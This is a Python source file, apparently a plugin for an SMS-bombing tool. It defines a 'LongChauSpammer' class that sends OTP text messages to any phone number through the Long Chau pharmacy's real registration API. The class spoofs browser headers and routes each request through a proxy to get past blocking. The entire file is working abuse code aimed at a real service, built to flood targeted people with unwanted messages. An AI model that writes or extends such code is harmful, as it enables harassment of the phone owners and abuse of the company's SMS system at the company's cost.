"""
Long Châu OTP spammer.
Sends OTP SMS via Long Chau pharmacy registration API.
"""
import httpx
from src.base import BaseSpammer


class LongChauSpammer(BaseSpammer):
    name = "LongChau"
    country = "VN"

    _URL = "https://api.nhathuoclongchau.com.vn/lccus/is/user/v2/send-verification"
    _HEADERS = {
        "Host": "api.nhathuoclongchau.com.vn",
        "Content-Type": "application/json",
        "Accept": "application/json, text/plain, */*",
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/136.0.0.0 Safari/537.36",
        "Origin": "https://nhathuoclongchau.com.vn",
        "Referer": "https://nhathuoclongchau.com.vn/",
        "Accept-Language": "vi-VN,vi;q=0.9,en-US;q=0.8,en;q=0.7",
    }

    def send(self, phone: str) -> bool:
        payload = {
            "phoneNumber": phone,
            "otpType": 0,
            "fromSys": "WEBKHLC",
        }
        try:
            with httpx.Client(timeout=10, proxy=self.get_proxy_url()) as client:
                r = client.post(self._URL, json=payload, headers=self._HEADERS)
                return r.status_code == 200
        except Exception:
            return False
